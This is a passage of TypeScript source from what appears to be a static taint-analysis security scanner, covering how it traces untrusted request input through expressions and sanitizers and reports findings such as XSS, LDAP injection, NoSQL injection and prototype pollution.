    sFile: IngestedFile,
    line: number,
    column: number,
    snippet: string,
  ) => {
    const engine = 'Layer 3 — Bounded Inter-Procedural Taint Engine';
    const description = `${title}. Source: \`${tv.sourceLabel}\` (${tv.sourceFile}:${tv.sourceLine}).`;
    emitOnce({
      ruleId,
      vulnFamily,
      sinkKey: `${ruleId}:line:${line}`,
      title,
      description,
      vulnerabilityCategory: title,
      cweId,
      owaspCategory: cweId === 'CWE-639' ? 'A01:2021 Broken Access Control' : cweId === 'CWE-532' ? 'A09:2021 Security Logging and Monitoring Failures' : 'A03:2021 Injection',
      severity,
      confidence: 'Medium',
      verificationStatus: 'Needs Review',
      verificationRationale: description,
      engine,
      file: sFile.path,
      line,
      column,
      evidence: buildCodeEvidence(sFile, line, engine),
      taintPath: makeFinalSteps(tv, title, sFile, line, snippet),
      perspectives: getRulePerspectives(ruleId),
      userFriendlyExplanation: description,
      technicalExplanation: description,
      recommendedRemediation: fix,
      verificationMethod: 'Repeat the request with a hostile value and confirm it is rejected.',
      references: [{ standard: 'CWE', id: cweId, label: title }],
      affectedComponents: ['Request Handling'],
    } as RawDetection);
  };

  const emitPollution = (tv: TaintValue, sFile: IngestedFile, line: number, column: number, snippet: string, sink: string) =>
    emitFinding('TAINT-PROTOTYPE-POLLUTION', 'prototype-pollution', 'CWE-1321', 'High', `Prototype Pollution: Request Keys Reach \`${sink}\``, 'Reject `__proto__`, `constructor` and `prototype` keys, or store entries in a Map.', tv, sFile, line, column, snippet);

  const tableFunctions = (m: ParsedModule, name: string): string[] => {
    const imp = m.imports.get(name);
    const from = imp ? graph.modulesByPath.get(imp.targetFilePath) : m;
    const owned = imp && from ? resolveExportedOwnerFromModule(graph, from, imp.importedName) : null;
    const methods = imp ? owned?.targetMod.methodsByOwner.get(owned.ownerName) ?? (imp.importedName === '*' ? from?.exportedFunctions : undefined) : m.methodsByOwner.get(name);
    // shortcut: 20 entries per table, raise it if large command tables turn up.
    return [...(methods?.keys() ?? [])].slice(0, 20);
  };
  /** Results per call or inline callback and scope: a call is evaluated more than once, and nesting would double the work at each level. */
  const knownRuns = new WeakMap<AstNode, Map<string, { ret: EvalResult; env: TaintEnv }>>();
  const analyzeOnce = (node: AstNode, context: string, env: TaintEnv, run: () => EvalResult) => {
    // A promise capture is written to from inside, and a received callback sees a scope outside this one: neither can be replayed.
    const key = env.promiseResolveCapture || [...env.localFns.values()].some((fn) => callbackScopes.has(fn)) ? null : `${context}|${envKey(env)}`;
    const runs = knownRuns.get(node) ?? new Map<string, { ret: EvalResult; env: TaintEnv }>();
    knownRuns.set(node, runs);
    let done = key === null ? undefined : runs.get(key);
    if (!done) {
      budget.callInvocations++;
      done = { ret: run(), env };
      if (key !== null && !isBudgetExhausted(budget)) runs.set(key, done);
    }
    // Guards edit values in place, so each caller gets its own copy.
    const { value, props } = done.ret;
    return { ret: { ...done.ret, value: value && cloneTaint(value), props: props && new Map([...props].map(([k, t]) => [k, cloneTaint(t)])) }, env: done.env };
  };
  const slots = requestSlots(graph.allModules);
  const schemas = new Schemas(graph.allModules);
  /** Where a function passed as an argument was written. */
  const callbackScopes = new WeakMap<AstNode, { mod: ParsedModule; env: TaintEnv; owner?: string }>();
  /** `res.writeHead(200, headers)` with `headers` holding `text/html` in the module it is imported from. */
  const sendsImportedHtmlHeaders = (m: ParsedModule): boolean => {
    const name = /\.writeHead\(\s*\w+\s*,\s*(\w+)\s*\)/.exec(m.file.content)?.[1];
    if (!name) return false;
    const declares = new RegExp(`\\b${name}\\s*=\\s*\\{[^}]*text/html`, 'i');
    return graph.allModules.some((other) => declares.test(other.file.content)
      && new RegExp(`['"][./\\w-]*/${other.file.path.split('/').pop()!.replace(/\.\w+$/, '')}(?:\\.\\w+)?['"]`).test(m.file.content));
  };

  const fsImportCache = new Map<string, Set<string>>();
  /** Local names imported from `fs` / `fs/promises`: `import { readFile } from 'node:fs/promises'`. */
  const fsImports = (m: ParsedModule) => {
    let names = fsImportCache.get(m.file.path);
    if (!names) {
      names = new Set();
      for (const match of m.file.content.matchAll(/(?:import\s*\{([^}]*)\}\s*from\s*|(?:const|let|var)\s*\{([^}]*)\}\s*=\s*require\(\s*)['"](?:node:)?fs(?:\/promises|-extra)?['"]/g)) {
        for (const part of (match[1] ?? match[2]).split(',')) {
          const [imported, local = imported] = part.trim().split(/\s+as\s+|\s*:\s*/);
          if (FS_SINKS.has(imported)) names.add(local);
        }
      }
      fsImportCache.set(m.file.path, names);
    }
    return names;
  };

  const analyzeModule = (mod: ParsedModule) => {
    if (isBudgetExhausted(budget)) {
      budget.flowsSkippedDueToBudgets++;
      return;
    }
    const file = mod.file;
    const layer = classifyFileLayer(file);
    const allowFrontend = (mode === 'frontend' || mode === 'fullstack') && layer !== 'backend';
    const allowBackend = (mode === 'backend' || mode === 'fullstack') && layer !== 'frontend';
    if (!allowFrontend && !allowBackend) return;
    filesAnalyzed++;

    const entries = findFrameworkEntries(mod.ast, mod.file.content, mod.file.path, hasAuth, graphqlRoots, recordGuards);

    const analyzeBody = (
      currentMod: ParsedModule,
      bodyNode: AstNode,
      env: TaintEnv,
      depth: number,
      callStack: Set<string>,
      isFrontendCtx: boolean,
      isBackendCtx: boolean,
      enclosingOwnerName?: string,
    ): EvalResult => {
      if (isBudgetExhausted(budget)) {
        budget.flowsSkippedDueToBudgets++;
        return { value: null };
      }
      budget.functionsAnalyzed++;
      const curFile = currentMod.file;
      const curCode = curFile.content;
      let returnResult: EvalResult = { value: null };
      let sawUnsanitizedReturn = false;

      /** The lines of a page template on which untrusted text is put in: `res.send(` itself may be far above them. */
      const htmlHoles = (body: AstNode, env: TaintEnv): number[] => {
        if (body.type !== 'TemplateLiteral') return [];
        const lines = ((body.expressions as AstNode[]) ?? []).flatMap((x) => {
          if (x.type === 'ConditionalExpression') return [...htmlHoles(x.consequent as AstNode, env), ...htmlHoles(x.alternate as AstNode, env)];
          return isUnsanitizedFor(evaluateExpr(x, env).value, 'html') ? [nodeLine(x)] : [];
        });
        return [...new Set(lines)].slice(0, 5);
      };
      const evaluateExpr = (expr: AstNode | null | undefined, curEnv: TaintEnv): EvalResult => {
        const result = evaluateExprRaw(expr, curEnv);
        // The name of an uploaded file is the client's text, whatever the file object itself is.
        if (result.value && /^req\.files\b/.test(result.value.sourceLabel) && /^(?:name|originalname)$/.test(getMemberName(expr) ?? '')) {
          result.value = cloneTaint(result.value);
          result.value.sanitizedFor.delete('html');
        }
        if (!result.value || !expr || !curEnv.checked?.size) return result;
        const text = nodeText(currentMod.file.content, unwrapTsExpr(expr)!);
        let contexts = curEnv.checked.get(text);
        // A checked `req.body` covers `req.body.name`.
        for (let at = text.lastIndexOf('.'); !contexts && at > 0; at = text.lastIndexOf('.', at - 1)) contexts = curEnv.checked.get(text.slice(0, at));
        return contexts ? { ...result, value: seal(cloneTaint(result.value!), contexts) } : result;
      };
      /** What an inline callback assigned to, or pushed onto, variables of the function around it. */
      const exportAssignments = (fnArg: AstNode, from: TaintEnv, to: TaintEnv) => {
        const own = new Set(((fnArg.params as AstNode[] | undefined) ?? []).map((p) => String(p.name)));
        const written = new Set<string>();
        walkAst(fnArg.body as AstNode, (n) => {
          if (n.type === 'VariableDeclarator') own.add(String((n.id as AstNode).name));
          if (n.type === 'AssignmentExpression' && (n.left as AstNode).type === 'Identifier') written.add(String((n.left as AstNode).name));
          if (n.type !== 'CallExpression' || !/^(?:push|unshift)$/.test(getMemberName(n.callee as AstNode) ?? '')) return;
          const list = unwrapTsExpr((n.callee as AstNode).object as AstNode)!;
          if (list.type === 'Identifier') written.add(String(list.name));
        });
        for (const name of written) {
          const held = own.has(name) ? undefined : from.vars.get(name);
          if (held) to.vars.set(name, cloneTaint(held));
        }
      };
      const evaluateExprRaw = (expr: AstNode | null | undefined, curEnv: TaintEnv): EvalResult => {
        if (!expr) return { value: null };
        budget.taintStepsEvaluated++;
        if (budget.taintStepsEvaluated % 128 === 0 && isBudgetExhausted(budget)) {
          budget.flowsSkippedDueToBudgets++;
          return { value: null };
        }

        // 1. Constant literal is always clean
        if (isConstantLiteralNode(expr)) {
          return { value: null };
        }

        // 2. Direct untrusted source expression (req.body.x, window.location.search, event.data, etc.)
        const directSource = expr.entered ? null : detectDirectUntrustedSource(
          curCode,
          expr,
          isFrontendCtx,
          isBackendCtx,
          curEnv.requestAliases,
        );
        if (directSource) {
          // `req.body.items.forEach((item) => ...)`: the callback is handed what was sent.
          if (((expr.arguments as AstNode[] | undefined) ?? []).some((a) => /^(?:Arrow)?FunctionExpression$/.test(a.type))) evaluateExpr({ ...expr, entered: true } as AstNode, curEnv);
          const value = makeSourceTaint(directSource, curFile, nodeLine(expr), nodeText(curCode, expr));
          // Header and route values are always strings.
          if (/^req\.(?:headers[.[]|params\b|url\b|originalUrl\b)/.test(directSource)) seal(value, ['nosql']);
          if (stripsOperators && /^req\.(?:body|query)\b/.test(directSource)) seal(value, ['nosql']);
          // The still-encoded route of the request itself: no markup, line break or foreign host in it.
          if (/^req\.(?:path|baseUrl)(?:\.|$)/.test(directSource)) seal(value, ['nosql', 'html', 'log', 'redirect']);
          // `req.body?.ref` and `c.req.header('X-Event')` are one field, though the label names the whole.
          const field = expr.type === 'CallExpression' ? getStringValue((expr.arguments as AstNode[])[0]) : getMemberName(expr);
          // One field of a query string that is not parsed into objects is text or a list, never `{ $ne: 1 }`.
          if (flatQuery && /^req\.query\b/.test(directSource) && field && field !== 'query') seal(value, ['nosql']);
          return { value: /^(?:body|headers|payload)$/.test(field ?? '') ? value : propertyOf(value, field) };
        }
        // `req.files.field` (express-fileupload) matters only when stored; multer keeps server paths there, so no other sink sees it.
        if (isBackendCtx && /^req\.files\.[\w$]+$/.test(nodeText(curCode, expr))) {
          return { value: seal(makeSourceTaint(nodeText(curCode, expr), curFile, nodeLine(expr), nodeText(curCode, expr))) };
        }

        // 3. Unwrap TypeScript type assertions / await / parens
        if (
          expr.type === 'AwaitExpression' ||
          expr.type === 'TSAsExpression' ||
          expr.type === 'TSNonNullExpression' ||
          expr.type === 'TSTypeAssertion' ||
          expr.type === 'ParenthesizedExpression'
        ) {
          const inner = (expr.argument || expr.expression) as AstNode | undefined;
          return evaluateExpr(inner, curEnv);
        }

        // 4. Identifier lookup (preserves whole-var taint, field-sensitive props, and HTML sanitizer proof!)
        if (expr.type === 'Identifier' && typeof expr.name === 'string') {
          const slot = isBackendCtx && !curEnv.vars.has(expr.name) && !curEnv.props.has(expr.name) ? slots.get(`${curFile.path}#${expr.name}`) : undefined;
          if (slot) return { value: makeSourceTaint(slot, curFile, nodeLine(expr), `${expr.name} = ${slot}`) };
          const v = curEnv.vars.get(expr.name) || null;
          const p = curEnv.props.get(expr.name);
          const provenHtml = curEnv.provenHtmlSanitizedVars.has(expr.name) || Boolean(v?.sanitizedFor.has('html'));
          return {
            value: v ? cloneTaint(v) : null,
            props: p ? new Map(Array.from(p.entries()).map(([k, tv]) => [k, cloneTaint(tv)])) : undefined,
            provenHtmlSanitized: provenHtml || undefined,
          };
        }

        // 5. MemberExpression / OptionalMemberExpression lookup (`payload.userId` vs `payload.role`!)
        if (expr.type === 'MemberExpression' || expr.type === 'OptionalMemberExpression') {
          const obj = expr.object as AstNode | undefined;
          const propName = getMemberName(expr);

          const slot = isBackendCtx && slots.size > 0 ? slots.get(nodeText(curCode, expr)) : undefined;
          if (slot && !curEnv.props.get(nodeText(curCode, obj))?.has(propName ?? '')) return { value: makeSourceTaint(slot, curFile, nodeLine(expr), nodeText(curCode, expr)) };

          if (obj?.type === 'ThisExpression' && propName) {
            const held = curEnv.props.get('this')?.get(propName);
            return { value: held ? cloneTaint(held) : null };
          }

          // Field-sensitive lookup on tracked object variable
          if (obj?.type === 'Identifier' && typeof obj.name === 'string') {
            const objProps = curEnv.props.get(obj.name);
            if (objProps && propName) {
              if (objProps.has(propName)) {
                return { value: cloneTaint(objProps.get(propName)!) };
              }
              // Filled under names that are not known here.
              if (objProps.has('*')) return { value: cloneTaint(objProps.get('*')!) };
              // Known clean sibling property on an object literal!
              if (!curEnv.vars.has(obj.name)) {
                return { value: null };
              }
            }
            const wholeObj = curEnv.vars.get(obj.name);
            if (wholeObj) {
              return { value: propertyOf(cloneTaint(wholeObj), propName) };
            }
          }

          // Nested member expression (`a.b.c`)
          const objEval = evaluateExpr(obj, curEnv);
          if (propName && objEval.props) {
            if (objEval.props.has(propName)) {
              return { value: cloneTaint(objEval.props.get(propName)!) };
            }
            if (!objEval.value) return { value: null };
          }
          if (objEval.value) return { value: propertyOf(objEval.value, propName) };
          return { value: null };
        }

        // 6. ObjectExpression — field-sensitive tracking (`{ userId: req.body.id, role: 'viewer' }`)
        if (expr.type === 'ObjectExpression') {
          const propMap = new Map<string, TaintValue>();
          let spreadTaint: TaintValue | null = null;
          for (const p of (expr.properties as AstNode[] | undefined) || []) {
            if (p.type === 'SpreadElement') {
              const spEval = evaluateExpr(p.argument as AstNode, curEnv);
              if (spEval.value) spreadTaint = combineTaint([spreadTaint, spEval.value]);
              if (spEval.props) {
                for (const [k, tv] of spEval.props.entries()) propMap.set(k, cloneTaint(tv));
              }
            } else if (p.type === 'ObjectProperty') {
              const keyName = String((p.key as AstNode | undefined)?.name || getStringValue(p.key as AstNode) || '');
              const valEval = evaluateExpr(p.value as AstNode, curEnv);
              // `{ $eq: x }` compares literally and `$search` accepts only a string.
              if (/^\$(?:eq|search)$/.test(keyName) && valEval.value) valEval.value.sanitizedFor.add('nosql');
              // `$where` runs its text, so having been turned into a string protects nothing.
              if (keyName === '$where' && valEval.value) (valEval.value = cloneTaint(valEval.value)).sanitizedFor.delete('nosql');
              if (keyName) {
                if (valEval.value) {
                  propMap.set(
                    keyName,
                    appendStep(valEval.value, {
                      role: 'propagator',
                      label: `Assigned to object property ".${keyName}"`,
                      file: curFile.path,
                      line: nodeLine(p),
                      snippet: nodeText(curCode, p).slice(0, 120),
                    }),
                  );
                } else if (valEval.props && valEval.props.size > 0) {
                  // Nested tainted object property
                  propMap.set(keyName, wholeOf(valEval)!);
                }
              }
            }
          }
          return {
            value: spreadTaint,
            props: propMap.size > 0 ? propMap : undefined,
          };
        }

        // 7. ArrayExpression
        if (expr.type === 'ArrayExpression') {
          const elements = ((expr.elements as (AstNode | null)[] | undefined) || []).filter((el): el is AstNode => Boolean(el));
          return { value: combineTaint(elements.map((el) => wholeOf(evaluateExpr((el.type === 'SpreadElement' ? el.argument : el) as AstNode, curEnv)))) };
        }

        // 8. TemplateLiteral & BinaryExpression (`+`)
        // Built text is a string (no operator object), and a literal `/path` or `https://host/` head pins where it points.
        if (expr.type === 'TemplateLiteral' || (expr.type === 'BinaryExpression' && expr.operator === '+')) {
          let head = '';
          const held: TaintValue[] = [];
          for (const part of textParts(expr)) {
            const tv = typeof part === 'string' ? null : evaluateExpr(part, curEnv).value;
            if (tv) held.push(tv);
            // `X` stands for a value of the project's own, such as a configured base URL.
            else if (held.length === 0) head += typeof part === 'string' ? part : 'X';
          }
          const raw = combineTaint(held);
          if (!raw) return { value: null };
          const text = nodeText(curCode, expr);
          // The text itself says it is an LDAP filter, whoever later runs the search.
          if (isBackendCtx && expr.type === 'TemplateLiteral' && isUnsanitizedFor(raw, 'sql') && /^\((?:[&|!]\(|(?:uid|cn|sAMAccountName|objectClass|mail)=)/.test(head)) {
            emitFinding('TAINT-LDAP-INJECTION', 'ldap-injection', 'CWE-90', 'High', 'LDAP Injection: Untrusted Input Built Into a Search Filter', 'Escape the value for LDAP filters or check it against an allow-list.', raw, curFile, nodeLine(expr), nodeCol(expr), text);
          }
          const pinned: SanitizerContext[] = /^(?:[\w+.-]+:\/\/)?[^/?#\\:]+(?::[\dX]+)?[/?#]/.test(head) ? ['nosql', 'redirect', 'ssrf'] : /^\/[^/\\]/.test(head) ? ['nosql', 'redirect'] : ['nosql'];
          if (head && raw.pathState.noDotDot) pinned.push('path');
          const value = seal(raw, pinned);
          if (/<[a-zA-Z]/.test(text)) value.inHtml = true;
          if (SQL_TEXT.test(text)) value.inSql = true;
          return { value };
        }
        if (expr.type === 'AssignmentExpression') {
          processAssignment(expr, curEnv);
          return (expr.left as AstNode).type === 'Identifier' ? evaluateExpr(expr.left as AstNode, curEnv) : { value: null };
        }
        if (expr.type === 'SequenceExpression') {
          return ((expr.expressions as AstNode[]) ?? []).map((e) => evaluateExpr(e, curEnv)).pop() ?? { value: null };
        }
        // The result is a flag or a number, but calls inside still run.
        if (expr.type === 'UnaryExpression' || expr.type === 'BinaryExpression') {
          for (const side of [expr.argument, expr.left, expr.right] as (AstNode | undefined)[]) evaluateExpr(side, curEnv);
          return { value: null };
        }

        // 9. LogicalExpression (`a || 'default'`, `a ?? 'default'`, `cond && expr`) & ConditionalExpression
        if (expr.type === 'LogicalExpression') {
          const leftStatic = evalStaticBooleanCondition(expr.left as AstNode);
          if (expr.operator === '&&' && leftStatic === false) {
            return { value: null };
          }
          const left = evaluateExpr(expr.left as AstNode, curEnv);
          if (expr.operator === '||' && leftStatic === true) {
            return left;
          }
          const right = evaluateExpr(expr.right as AstNode, curEnv);
          const rightIsSafeFallback =
            isConstantLiteralNode(expr.right as AstNode) || Boolean(right.provenHtmlSanitized);
          if (left.value) {
            if (expr.operator === '&&' && right.value) {
              const condText = nodeText(curCode, expr.left as AstNode).slice(0, 70);
              const tagged = addBranchCondition(right.value, `${condText} && ...`);
              tagged.certainty = 'potential';
              return { value: tagged };
            }
            // `input && escaped`: the input itself is only the result when it is empty.
            if (expr.operator === '&&') return right;
            return {
              ...left,
              provenHtmlSanitized: left.provenHtmlSanitized && rightIsSafeFallback ? true : undefined,
            };
          }
          if (left.provenHtmlSanitized && rightIsSafeFallback) {
            return { value: right.value, props: right.props, provenHtmlSanitized: true };
          }
          if (expr.operator === '&&' && right.value) {
            const condText = nodeText(curCode, expr.left as AstNode).slice(0, 70);
            const tagged = addBranchCondition(right.value, `${condText} && ...`);
            tagged.certainty = 'potential';
            return { ...right, value: tagged };
          }
          return right;
        }
        if (expr.type === 'ConditionalExpression') {
          const testStatic = evalStaticBooleanCondition(expr.test as AstNode);
          if (testStatic === true) {
            return evaluateExpr(expr.consequent as AstNode, curEnv);
          }
          if (testStatic === false) {
            return evaluateExpr(expr.alternate as AstNode, curEnv);
          }
          const condText = nodeText(curCode, expr.test as AstNode).slice(0, 70);
          // `ALLOWED.includes(x) ? x : 'default'` yields only listed values.
          const listed = /^(?:[A-Z][A-Z0-9_]+|\[[^\]]*\]|new Set\([^)]*\))\.(?:includes|has)\(\s*([\w.]+)\s*\)$/.exec(nodeText(curCode, expr.test as AstNode));
          if (listed && nodeText(curCode, expr.consequent as AstNode) === listed[1]) return evaluateExpr(expr.alternate as AstNode, curEnv);
          const cons = evaluateExpr(expr.consequent as AstNode, curEnv);
          const alt = evaluateExpr(expr.alternate as AstNode, curEnv);
          const bothHtmlSafe =
            (Boolean(cons.provenHtmlSanitized) || isConstantLiteralNode(expr.consequent as AstNode)) &&
            (Boolean(alt.provenHtmlSanitized) || isConstantLiteralNode(expr.alternate as AstNode)) &&
            (Boolean(cons.provenHtmlSanitized) || Boolean(alt.provenHtmlSanitized));
          if (cons.value && alt.value) {
            return {
              value: joinTaintValues(
                addBranchCondition(cons.value, `${condText} ? ...`),
                addBranchCondition(alt.value, `!(${condText}) ? ...`),
              ),
              provenHtmlSanitized: bothHtmlSafe || undefined,
            };
          }
          if (cons.value) {
            const tagged = addBranchCondition(cons.value, `${condText} ? ...`);
            tagged.certainty = 'potential';
            return { ...cons, value: tagged, provenHtmlSanitized: bothHtmlSafe || undefined };
          }
          if (alt.value) {
            const tagged = addBranchCondition(alt.value, `!(${condText}) ? ...`);
            tagged.certainty = 'potential';
            return { ...alt, value: tagged, provenHtmlSanitized: bothHtmlSafe || undefined };
          }
          return { value: null, provenHtmlSanitized: bothHtmlSafe || undefined };
        }

        // 10. NewExpression (`new Promise(...)`, `new URLSearchParams(...)`, `new ObjectId(...)`, `new Function(...)`)
        if (expr.type === 'NewExpression') {
          const calleeName = nodeText(curCode, expr.callee as AstNode);
          const args = (expr.arguments as AstNode[] | undefined) || [];
          if (calleeName === 'AdmZip' && args[0]) return { value: evaluateExpr(args[0], curEnv).value };
          if (calleeName === 'Promise' && args.length >= 1) {
            const executor = unwrapTsExpr(args[0]);
            if (
              executor &&
              (executor.type === 'ArrowFunctionExpression' || executor.type === 'FunctionExpression') &&
              executor.body &&
              depth < budget.maxDepth &&
              !isBudgetExhausted(budget)
            ) {
              const execId = `${curFile.path}::promise-exec@${nodeLine(executor)}`;
              if (!callStack.has(execId)) {
                budget.callInvocations++;
                const execParams = (executor.params as AstNode[] | undefined) || [];
                const resolveParam =
                  execParams[0]?.type === 'Identifier' && typeof execParams[0].name === 'string'
                    ? execParams[0].name
                    : '';
                const capture: { paramName: string; resolved: EvalResult | null } | undefined =
                  resolveParam ? { paramName: resolveParam, resolved: null } : undefined;
                const execEnv = cloneEnv(curEnv);
                execEnv.promiseResolveCapture = capture;
                const nextStack = new Set(callStack);
                nextStack.add(execId);
                analyzeBody(
                  currentMod,
                  executor.body as AstNode,
                  execEnv,
                  depth + 1,
                  nextStack,
                  isFrontendCtx,
                  isBackendCtx,
                  enclosingOwnerName,
                );
                if (capture?.resolved && (capture.resolved.value || capture.resolved.props)) {
                  return capture.resolved;
                }
              }
            }
            return { value: null };
          }
          if (calleeName === 'URL' && args.length >= 1) {
            const { value } = evaluateExpr(args[0], curEnv);
            // The parser already resolved any `..` in the path.
            const props = new Map<string, TaintValue>(value ? [['pathname', seal(cloneTaint(value), ['path', 'nosql', 'html'])]] : []);
            // The page's own address with a changed query still leads to this site; a value read out of it may not.
            if (value && /^(?:window\.)?location\.href$/.test(nodeText(curCode, args[0]))) {
              for (const part of ['searchParams', 'search', 'hash']) props.set(part, cloneTaint(value));
              return { value: seal(cloneTaint(value), ['redirect']), props };
            }
            if (value) return { value, props };
          }
          if ((calleeName === 'Response' || calleeName === 'NextResponse') && args.length >= 2 && /text\/html/i.test(nodeText(curCode, args[1]))) {
            const tv = evaluateExpr(args[0], curEnv).value;
            if (isBackendCtx && isUnsanitizedFor(tv, 'html')) emitFinding('TAINT-REFLECTED-XSS', 'reflected-xss', 'CWE-79', 'High', 'Server-Side Reflected XSS in an HTML Response', 'Escape the value for HTML, or answer with JSON.', tv, curFile, nodeLine(expr), nodeCol(expr), nodeText(curCode, expr));
          }
          if (calleeName === 'URLSearchParams' && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            if (inner.value) return inner;
          }
          if (calleeName === 'ObjectId' || calleeName.endsWith('.ObjectId')) {
            if (args.length >= 1) {
              const inner = evaluateExpr(args[0], curEnv);
              if (inner.value) {
                const s = cloneTaint(inner.value);
                s.sanitizedFor.add('nosql');
                return { value: s };
              }
            }
          }
          if (calleeName === 'Function' || calleeName === 'RegExp') {
            checkSinkCallOrNew(currentMod, expr, curEnv, isFrontendCtx, isBackendCtx);
          }
          return { value: null, props: fieldsOf(expr, curEnv) };
        }

        // 11. CallExpression / OptionalCallExpression — context-sensitive sanitizers, path builders, API sources, sinks, and bounded inter-procedural calls!
        if (expr.type === 'CallExpression' || expr.type === 'OptionalCallExpression') {
          const callee = expr.callee as AstNode | undefined;
          const args = (expr.arguments as AstNode[] | undefined) || [];
          const calleeText = nodeText(curCode, callee);
          const isMember = callee?.type === 'MemberExpression' || callee?.type === 'OptionalMemberExpression';
          const mName = isMember ? getMemberName(callee) : null;

          // Evaluate sinks first (so `db.query(...)`, `User.find(...)`, etc. are checked even inside expressions)
          if (!expr.dispatched) checkSinkCallOrNew(currentMod, expr, curEnv, isFrontendCtx, isBackendCtx);
          const built = unwrapTsExpr(expr.callee as AstNode);
          // `dot.compile(source)()` runs the compiler inside the callee.
          if (built?.type === 'NewExpression' || built?.type === 'CallExpression') evaluateExpr(built, curEnv);
          // `res.json({ page: await fetch(url) })`: the answer is harmless, the calls that make it still run.
          if (isBackendCtx && mName === 'json') for (const a of args) evaluateExpr(a, curEnv);

          // Context-sensitive sanitizers
          if (
            (/^(?:DOMPurify\.sanitize|sanitizeHtml|escapeHtml|xss|he\.encode)$/.test(calleeText) ||
              (mName === 'sanitize' && /DOMPurify|purify/i.test(calleeText))) &&
            args.length >= 1
          ) {
            const inner = evaluateExpr(args[0], curEnv);
            if (inner.value) {
              const next = appendStep(inner.value, {
                role: 'propagator',
                label: `Sanitized for HTML context via ${calleeText}()`,
                file: curFile.path,
                line: nodeLine(expr),
                snippet: nodeText(curCode, expr).slice(0, 120),
              });
              next.sanitizedFor.add('html');
              return { value: next, provenHtmlSanitized: true };
            }
            return { value: null, provenHtmlSanitized: true };
          }

          // Capture `resolve(val)` inside a `new Promise((resolve, reject) => ...)` executor
          if (
            curEnv.promiseResolveCapture &&
            callee?.type === 'Identifier' &&
            callee.name === curEnv.promiseResolveCapture.paramName &&
            args.length >= 1
          ) {
            const resolvedEval = evaluateExpr(args[0], curEnv);
            if (resolvedEval.value || resolvedEval.props || resolvedEval.provenHtmlSanitized) {
              curEnv.promiseResolveCapture.resolved = resolvedEval;
            }
          }

          if (/^(?:Number|parseInt|parseFloat|Boolean)$/.test(calleeText) && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            if (inner.value) {
              const next = appendStep(inner.value, {
                role: 'propagator',
                label: `Coerced to numeric/boolean scalar via ${calleeText}()`,
                file: curFile.path,
                line: nodeLine(expr),
                snippet: nodeText(curCode, expr).slice(0, 120),
              });
              return { value: seal(next) };
            }
            return { value: null };
          }

          if ((calleeText === 'String' && args.length >= 1) || mName === 'toString') {
            const targetArg = mName === 'toString' && callee?.type === 'MemberExpression' ? (callee.object as AstNode) : args[0];
            const inner = evaluateExpr(targetArg, curEnv);
            if (inner.value) {
              const next = appendStep(inner.value, {
                role: 'propagator',
                label: 'Coerced to primitive string (blocks NoSQL operator objects only)',
                file: curFile.path,
                line: nodeLine(expr),
                snippet: nodeText(curCode, expr).slice(0, 120),
              });
              next.sanitizedFor.add('nosql');
              // The alphabet of these encodings has no markup.
              if (mName === 'toString' && /^(?:base64(?:url)?|hex)$/.test(getStringValue(args[0]) ?? '')) next.sanitizedFor.add('html');
              return { value: next };
            }
            return { value: null };
          }

          if (/(?:ldap\w*\.|\b)escape\w*(?:Ldap|LDAP|Filter|XPath)\w*$|ldap\.escape$/.test(calleeText) && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            return { value: inner.value ? seal(inner.value, ['sql']) : null };
          }

          if (/mongoSanitize|sanitizeFilter/.test(calleeText) && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            if (inner.value) {
              const next = cloneTaint(inner.value);
              next.sanitizedFor.add('nosql');
              return { value: next };
            }
            if (inner.props) {
              const nextProps = new Map<string, TaintValue>();
              for (const [k, tv] of inner.props.entries()) {
                const c = cloneTaint(tv);
                c.sanitizedFor.add('nosql');
                nextProps.set(k, c);
              }
              return { value: null, props: nextProps };
            }
            return { value: null };
          }

          // Mongoose casts the id and throws on anything that is not one, so no text of the client gets past it (an operator object still does).
          if (usesMongoose && /^[A-Z]\w*\.findById(?:And(?:Update|Delete|Remove))?$/.test(calleeText) && args[0]?.type === 'Identifier') {
            const id = String(args[0].name);
            const held = curEnv.vars.get(id);
            if (held) curEnv.vars.set(id, seal(cloneTaint(held), ['log']));
          }

          // Serialised text keeps every line break of a value escaped.
          if (calleeText === 'JSON.stringify' && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            const held = inner.value ?? (args[0].type === 'ObjectExpression' ? [...(inner.props?.values() ?? [])][0] : undefined);
            if (held) {
              return { value: appendStep(held, { role: 'propagator', label: SERIALISED, file: curFile.path, line: nodeLine(expr), snippet: nodeText(curCode, expr).slice(0, 120) }) };
            }
          }

          // encodeURIComponent() / decodeURIComponent() / decodeURI() do NOT sanitize HTML XSS, SQL, CMDi, or Path Traversal!
          if (/^(?:encodeURIComponent|decodeURIComponent|decodeURI|encodeURI)$/.test(calleeText) && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            if (inner.value) {
              const next = appendStep(inner.value, {
                role: 'propagator',
                label: `Passed through ${calleeText}() (URL encoding/decoding; NOT safe for SQL/Path)`,
                file: curFile.path,
                line: nodeLine(expr),
                snippet: nodeText(curCode, expr).slice(0, 120),
              });
              // A component-encoded value has no `<`, `:` or `/` left.
              if (calleeText === 'encodeURIComponent') seal(next, ['html', 'redirect', 'path']);
              // `%2e%2e%2f` only becomes a path step now, after any earlier check.
              else if (calleeText !== 'encodeURI' && !next.sanitizedFor.has('code')) {
                next.sanitizedFor.delete('path');
                next.sanitizedFor.delete('html');
                next.pathState.hasSeparatorBoundaryCheck = false;
              }
              return { value: next };
            }
            return { value: null };
          }

          // Promise.resolve(x) preserves taint across async Promise chains
          if (calleeText === 'Promise.resolve' && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            if (inner.value || inner.props || inner.provenHtmlSanitized) {
              return inner;
            }
            return { value: null };
          }

          // Promise `.then((val) => ...)` chains propagate taint from the resolved Promise into the callback parameter
          if (isMember && mName === 'then' && args.length >= 1 && depth < budget.maxDepth && !isBudgetExhausted(budget)) {
            const objEval = evaluateExpr(callee.object as AstNode, curEnv);
            const onFulfilled = args[0];
            if (
              (onFulfilled.type === 'ArrowFunctionExpression' || onFulfilled.type === 'FunctionExpression') &&
              onFulfilled.body
            ) {
              const cbId = `${curFile.path}::then@${nodeLine(onFulfilled)}`;
              if (!callStack.has(cbId)) {
                budget.callInvocations++;
                const cbEnv = cloneEnv(curEnv);
                const cbParams = (onFulfilled.params as AstNode[] | undefined) || [];
                const firstParam = cbParams[0];
                if (firstParam && (objEval.value || objEval.props || objEval.provenHtmlSanitized)) {
                  const propagated: EvalResult = {
